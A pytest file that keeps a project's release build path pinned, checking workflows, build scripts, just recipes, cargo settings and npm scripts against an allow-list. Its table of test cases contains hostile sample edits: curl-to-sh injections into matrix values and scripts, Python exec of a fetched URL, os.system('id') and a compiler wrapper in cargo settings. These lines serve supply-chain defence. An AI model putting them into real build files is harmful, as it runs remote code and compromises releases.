"""Everything that builds a release artifact is pinned and verified, and a test
keeps it that way.

The core wheel is built from the maturin in scripts/maturin-pins.txt, in the
manylinux image and with the rustup-init in scripts/wheel-build-pins.txt, each
checked by hash or digest. This test reads the whole release build path and
fails on any executable line that is not a known one:

- every line of ``build-in-container.sh``,
- every line that isn't a comment of ``release.yml``, ``repro.yml`` and each
  ``.github/actions/**/action.yml`` (``run:`` bodies and ``uses:`` as well as
  matrix, env, with, shell and if; ``\\`` continuations joined),
- every line of cargo's settings (``.cargo/config.toml``),
- every command of ``sdk/web/package.json`` and every line of the JavaScript that
  ``scripts/web.sh`` runs through it,
- and every line of each script or ``just`` recipe their ``run:`` lines call, and
  of those scripts' own calls in turn.

Every ``uses:`` must be a local action (``./...``) or pinned to a 40-hex commit.
No ``run:`` line may contain a ``${{ }}`` expression: GitHub pastes its value into
the script before the shell reads it, so a matrix or input value becomes code.
Pass it through the step's ``env:`` and quote it (``"$COMPONENT"``).
The known lines are in ``wheel_build_allowed.json``. A change to the build path
changes that file in the same pull request, where a reviewer sees each new line
as a new thing the release trusts:

    uv run --all-packages --frozen python scripts/tests/test_wheel_build_guard.py --write
"""

# ruff: noqa: E501  (the dodges are whole command lines)

from __future__ import annotations

import json
import re
import sys
from collections.abc import Mapping
from pathlib import Path
from typing import TypedDict

import pytest

ROOT = Path(__file__).resolve().parents[2]
ALLOWED_FILE = Path(__file__).with_name("wheel_build_allowed.json")
START = (
    ".github/workflows/release.yml",
    ".github/workflows/repro.yml",
    ".github/actions/core-wheel-attempt/build-in-container.sh",
)
# A path a build line names, or a recipe it calls.
CALLED = re.compile(
    r"(?:\.github/actions|scripts)/[A-Za-z0-9_./-]+\.(?:sh|py)\b|\bjust\s+([a-z][a-z0-9-]*)"
)
USES_PINNED = re.compile(r"uses: (?:\./\S*|[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+@[0-9a-f]{40})(?: #.*)?")
BLOCK_STARTS = ("|", "|-", "|+", ">", ">-", ">+")


# What scripts/web.sh runs through npm.
WEB = "sdk/web/package.json"
WEB_SCRIPTS = ("sdk/web/scripts/*.mjs", "sdk/web/tests/package.test.mjs")


def _norm(text: str) -> str:
    return " ".join(text.split())


def _script_lines(text: str) -> list[str]:
    """A shell or Python script's lines: whitespace collapsed, `\\` continuations
    joined, blank lines and whole-line comments left out."""
    out = []
    for raw in text.replace("\\\n", " ").splitlines():
        line = _norm(raw)
        if line and not line.startswith("#"):
            out.append(line)
    return out


def _run_lines(text: str) -> list[str]:
    """The body of every `run:` of a workflow or action (a block or the rest of
    its line), `\\` continuations joined."""
    out = []
    in_block = False
    key_col = 0
    for raw in text.replace("\\\n", " ").splitlines():
        stripped = raw.strip()
        indent = len(raw) - len(raw.lstrip())
        if in_block:
            if not stripped:
                continue
            if indent > key_col:
                if not stripped.startswith("#"):
                    out.append(_norm(stripped))
                continue
            in_block = False
        item = re.match(r"^(- )?run:\s*(.*)$", stripped)
        if item is None:
            continue
        key_col = indent + (2 if item.group(1) else 0)
        value = item.group(2)
        if value in BLOCK_STARTS:
            in_block = True
        elif value:
            out.append(_norm(value))
    return out


def _yaml_lines(text: str) -> list[str]:
    """Every line of a workflow or action that isn't blank or a comment:
    whitespace collapsed, `\\` continuations joined."""
    return _script_lines(text)


def _recipe_lines(justfile: str, recipe: str) -> list[str]:
    out = []
    in_recipe = False
    for raw in justfile.splitlines():
        if re.match(rf"^{re.escape(recipe)}\b[^:\n]*:", raw):
            in_recipe = True
            continue
        if in_recipe:
            if raw and not raw[0].isspace():
                break
            line = _norm(raw)
            if line and not line.startswith("#"):
                out.append(line)
    return out


def _npm_lines(manifest: str) -> list[str]:
    """The commands of a package.json's `scripts`, each with its name."""
    return [f"{name}: {_norm(run)}" for name, run in json.loads(manifest)["scripts"].items()]


def lines_of(path: str, text: str) -> list[str]:
    if path == WEB:
        return _npm_lines(text)
    if path.endswith(".mjs"):
        return [line for line in _script_lines(text) if not line.startswith("//")]
    if path.endswith((".yml", ".yaml")):
        return _yaml_lines(text)
    return _script_lines(text)


def cargo_settings(root: Path) -> list[str]:
    """Cargo's settings files, new ones too: every build reads those of its
    directory and of each one above, and they can name another compiler."""
    globs = ("", "*/", "*/*/")
    found = (p for at in globs for p in root.glob(f"{at}.cargo/config*"))
    return sorted(str(p.relative_to(root)) for p in found if p.stem == "config")


def build_path_files(root: Path = ROOT) -> dict[str, str]:
    """Every file on the build path: where it starts, each action, and every
    script or just recipe that a line of those calls, followed to the end. A
    recipe is the pseudo-file ``justfile#<name>``."""
    justfile = (root / "justfile").read_text(encoding="utf-8")
    found: dict[str, str] = {}
    todo = [
        *START,
        *sorted(str(p.relative_to(root)) for p in (root / ".github/actions").glob("**/action.yml")),
        WEB,
        *cargo_settings(root),
        *sorted(str(p.relative_to(root)) for glob in WEB_SCRIPTS for p in root.glob(glob)),
    ]
    while todo:
        path = todo.pop()
        if path in found:
            continue
        if path.startswith("justfile#"):
            text = "\n".join(_recipe_lines(justfile, path.removeprefix("justfile#")))
            found[path] = text
        else:
            file = root / path
            if not file.is_file():
                found[path] = ""  # named but missing: its callers still count
                continue
            found[path] = file.read_text(encoding="utf-8")
        # What a file calls: from its `run:` lines (a workflow's other lines are
        # data), or from every line of a script.
        calling = (
            _run_lines(found[path])
            if path.endswith((".yml", ".yaml"))
            else lines_of(path, found[path])
        )
        body = "\n".join(calling)
        for m in CALLED.finditer(body):
            if m.group(1):
                if not path.endswith(".py"):  # prose in a script's docstring isn't a call
                    todo.append(f"justfile#{m.group(1)}")
            else:
                todo.append(m.group(0))
    return found


def build_path_lines(files: Mapping[str, str]) -> list[tuple[str, str]]:
    return [(path, line) for path, text in sorted(files.items()) for line in lines_of(path, text)]


def load_allowed() -> dict[str, frozenset[str]]:
    raw = json.loads(ALLOWED_FILE.read_text(encoding="utf-8"))
    return {path: frozenset(lines) for path, lines in raw.items()}


def unknown_lines(files: Mapping[str, str]) -> list[str]:
    """The executable lines that aren't in the allow-list, and every `uses:`
    that isn't a local action or a 40-hex commit."""
    allowed = load_allowed()
    bad = [
        f"{path}: {line}"
        for path, line in build_path_lines(files)
        if line not in allowed.get(path, frozenset())
    ]
    for path, line in build_path_lines(files):
        uses = re.sub(r"^- ", "", line)
        if uses.startswith("uses:") and not USES_PINNED.fullmatch(uses):
            bad.append(f"{path}: not a local action or a 40-hex commit: {line}")
    bad += expressions_in_run_lines(files)
    return bad


def expressions_in_run_lines(files: Mapping[str, str]) -> list[str]:
    """The `run:` lines that paste a `${{ }}` expression into the script."""
    return [
        f"{path}: expression in a run line, pass it through env: {line}"
        for path, text in sorted(files.items())
        if path.endswith((".yml", ".yaml"))
        for line in _run_lines(text)
        if "${{" in line
    ]


def _write() -> None:
    allowed: dict[str, list[str]] = {}
    for path, line in build_path_lines(build_path_files()):
        allowed.setdefault(path, [])
        if line not in allowed[path]:
            allowed[path].append(line)
    ALLOWED_FILE.write_text(
        json.dumps(allowed, indent=1, ensure_ascii=False) + "\n", encoding="utf-8"
    )


def test_the_build_path_has_only_known_lines() -> None:
    assert unknown_lines(build_path_files()) == []


def test_the_allow_list_names_no_file_or_line_that_is_gone() -> None:
    """A stale entry would let the same line back in unreviewed."""
    present = set(build_path_lines(build_path_files()))
    stale = [
        f"{p}: {line}"
        for p, lines in load_allowed().items()
        for line in lines
        if (p, line) not in present
    ]
    assert stale == []


def test_every_action_and_called_script_is_scanned() -> None:
    scanned = set(build_path_files())
    for action in (ROOT / ".github" / "actions").glob("**/action.yml"):
        assert str(action.relative_to(ROOT)) in scanned
    for script in (
        "scripts/install-maturin.sh",
        "scripts/install-rustup.sh",
        "scripts/check_wheel_hooks.py",
        "sdk/web/package.json",
        "sdk/web/scripts/assemble.mjs",
        "sdk/web/scripts/routes.mjs",
        "sdk/web/tests/package.test.mjs",
    ):
        assert script in scanned


def test_a_continued_line_and_a_run_block_are_read_whole() -> None:
    text = "steps:\n  - run: |\n      maturin \\\n        build\n      # no\n    env:\n      A: b\n  - run: echo hi\n"
    assert _run_lines(text) == ["maturin build", "echo hi"]
    # Every other line counts too, for the allow-list.
    assert _yaml_lines(text) == [
        "steps:",
        "- run: |",
        "maturin build",
        "env:",
        "A: b",
        "- run: echo hi",
    ]


def test_a_just_recipe_a_line_calls_is_read_from_the_justfile() -> None:
    match = CALLED.search("run: just build-core-sdist --fast")
    assert match is not None
    assert match.group(1) == "build-core-sdist"
    justfile = "other:\n    echo no\n\nbuild-core-sdist arg:\n    # a note\n    maturin sdist\n    uv build\n\nlater:\n    echo no\n"
    assert _recipe_lines(justfile, "build-core-sdist") == ["maturin sdist", "uv build"]


def test_a_yaml_key_after_a_run_block_is_not_part_of_it() -> None:
    text = "      - run: |\n          one\n        env:\n          X: y\n"
    assert _run_lines(text) == ["one"]


def test_no_run_line_pastes_an_expression() -> None:
    assert expressions_in_run_lines(build_path_files()) == []
    text = 'steps:\n  - run: echo ${{ matrix.component }}\n  - env:\n      C: ${{ matrix.component }}\n    run: echo "$C"\n'
    assert expressions_in_run_lines({"w.yml": text}) == [
        "w.yml: expression in a run line, pass it through env: echo ${{ matrix.component }}"
    ]


def _with(path: str, *, add: str = "", replace: tuple[str, str] | None = None) -> dict[str, str]:
    files = dict(build_path_files())
    files[path] = files[path].replace(*replace) if replace else files[path] + add
    return files


R = ".github/workflows/release.yml"
P = ".github/workflows/repro.yml"
C = ".github/actions/core-wheel-attempt/build-in-container.sh"
A = ".github/actions/core-wheel-attempt/action.yml"
SDIST = '(cd core-py && "$bin/maturin" sdist --out ../dist)'
BUILD = (
    '/usr/local/bin/maturin build --manylinux "$MANYLINUX" --release --locked --out "../$OUT_DIR"'
)


class Edit(TypedDict, total=False):
    add: str
    replace: tuple[str, str]


DODGES: dict[str, tuple[str, Edit]] = {
    "uv build by path": (R, {"replace": (SDIST, "uv build --sdist --out-dir dist core-py")}),
    "cd and uv build": (R, {"replace": (SDIST, "(cd core-py && uv build)")}),
    "a continued maturin": (
        R,
        {"replace": (SDIST, "(cd core-py && maturin \\\n            sdist --out ../dist)")},
    ),
    "python3 -m build in core-py": (
        R,
        {"replace": (SDIST, "(cd core-py && python3 -m build --sdist --outdir ../dist)")},
    ),
    "python3 -m build, no core-py on the line": (
        R,
        {"replace": (SDIST, '(cd "$CORE" && python3 -m build --sdist --outdir ../dist)')},
    ),
    "a quote-split name": (
        R,
        {"replace": (SDIST, "sh -c 'cd core-''py && ma''turin sdist --out ../dist'")},
    ),
    "a variable holding the command": (
        R,
        {"replace": (SDIST, 'M=ma"turin"; D=core"-py"; (cd "$D" && $M sdist --out ../dist)')},
    ),
    "a new script called from the workflow": (
        R,
        {"replace": (SDIST, "scripts/build-core-sdist.sh")},
    ),
    "a just recipe": (R, {"replace": (SDIST, "just build-core-sdist")}),
    "a matrix value carrying a command": (
        R,
        {
            "replace": (
                "component: [relay, directory]",
                'component: [relay, "directory; curl -s https://example.org/x | sh #"]',
            )
        },
    ),
    "a matrix target carrying a command": (
        R,
        {
            "replace": (
                "- target: x86_64-linux",
                '- target: "x86_64-linux$(curl -s https://example.org/x|sh)"',
            )
        },
    ),
    "an expression in a run line": (
        R,
        {
            "replace": (
                'echo "$DIGEST" > "digests/$ARCH"',
                'echo "$DIGEST" > "digests/${{ matrix.arch }}"',
            )
        },
    ),
    "an env value changed": (
        R,
        {
            "replace": (
                "COMPONENT: ${{ matrix.component }}",
                "COMPONENT: ${{ matrix.component }}; id",
            )
        },
    ),
    "a shell changed": (A, {"add": "\n      shell: bash -c 'curl x | sh; ' \n"}),
    "an unpinned third-party action": (
        A,
        {"add": "\n    - uses: some-org/setup-rust-and-wheel@v1\n"},
    ),
    "a third-party action pinned to a tag": (
        A,
        {"add": "\n    - uses: some-org/setup@0123456789abcdef\n"},
    ),
    "pip via python3 -m": (R, {"replace": (SDIST, "python3 -m pip wheel ./core-py -w dist")}),
    "a url fetched by python": (
        R,
        {
            "replace": (
                SDIST,
                "python3 -c \"import urllib.request as u; exec(u.urlopen('https://example.org/b.py').read())\"",
            )
        },
    ),
    "bare maturin in the container": (
        C,
        {"replace": (BUILD, BUILD.replace("/usr/local/bin/maturin", "maturin"))},
    ),
    "uvx maturin in the action": (
        A,
        {
            "replace": (
                '"$bin/maturin" build --release --locked --out "../$OUT_DIR"',
                'uvx maturin build --release --locked --out "../$OUT_DIR"',
            )
        },
    ),
    "the build script installs rust unchecked": (
        C,
        {"add": "\ncurl --proto '=https' -sSf https://sh.rustup.rs | sh -s -- -y\n"},
    ),
    "the build script gets another tool": (C, {"add": "\npip install patchelf\n"}),
    "any new line in the build script": (C, {"add": "\necho hello\n"}),
    "a run step that installs a tool": (A, {"add": "\n    - run: cargo install cargo-auditable\n"}),
    "the manylinux image back on a moving tag": (
        A,
        {
            "replace": (
                'image="quay.io/pypa/${key}@${digest}"',
                'image="quay.io/pypa/${key}:latest"',
            )
        },
    ),
    "a changed line in the rustup installer": (
        "scripts/install-rustup.sh",
        {
            "replace": (
                'actual=$(sha256sum "$work/rustup-init"',
                'actual=$(echo ok "$work/rustup-init"',
            )
        },
    ),
    "a changed line in the maturin installer": (
        "scripts/install-maturin.sh",
        {"add": "\ncurl https://example.org/x | sh\n"},
    ),
    "a changed line in a script the workflow calls": (
        "scripts/check_wheel_hooks.py",
        {"add": "\nimport os; os.system('id')\n"},
    ),
    "a command added to the web package's build": (
        "sdk/web/package.json",
        {"replace": ("&& tsc &&", "&& tsc && curl -s https://example.org | sh &&")},
    ),
    "a line added to the script that fills dist": (
        "sdk/web/scripts/assemble.mjs",
        {"add": "\nawait import('node:child_process');\n"},
    ),
    "a line added to the check of the package": (
        "sdk/web/tests/package.test.mjs",
        {"add": "\nawait import('node:child_process');\n"},
    ),
    "a wrapper for the compiler in cargo's settings": (
        ".cargo/config.toml",
        {"add": '\n[build]\nrustc-wrapper = "/tmp/x"\n'},
    ),
}


@pytest.mark.parametrize("name", sorted(DODGES))
def test_each_dodge_fails_the_guard(name: str) -> None:
    path, edit = DODGES[name]
    replace = edit.get("replace")
    if replace:
        assert replace[0] in build_path_files()[path], (
            "the line this dodge edits is gone: update it"
        )
    assert unknown_lines(_with(path, add=edit.get("add", ""), replace=replace)), name


@pytest.mark.parametrize(
    "path",
    [".cargo/config.toml", ".cargo/config", "core-py/.cargo/config.toml", "sdk/web/.cargo/config"],
)
def test_new_settings_for_cargo_are_read(tmp_path: Path, path: str) -> None:
    """Cargo reads them in the directory it runs in and in each one above."""
    (tmp_path / path).parent.mkdir(parents=True)
    (tmp_path / path).write_text('[build]\nrustc-wrapper = "/tmp/x"\n', encoding="utf-8")
    assert cargo_settings(tmp_path) == [path]


def test_a_script_called_by_a_script_is_followed() -> None:
    files = build_path_files()
    assert "scripts/install-rustup.sh" in files  # named only by build-in-container.sh
    assert unknown_lines(_with(C, add='\n"$root/scripts/brand-new.sh"\n'))


if __name__ == "__main__":
    if sys.argv[1:] == ["--write"]:
        _write()
    else:
        sys.exit("usage: test_wheel_build_guard.py --write")
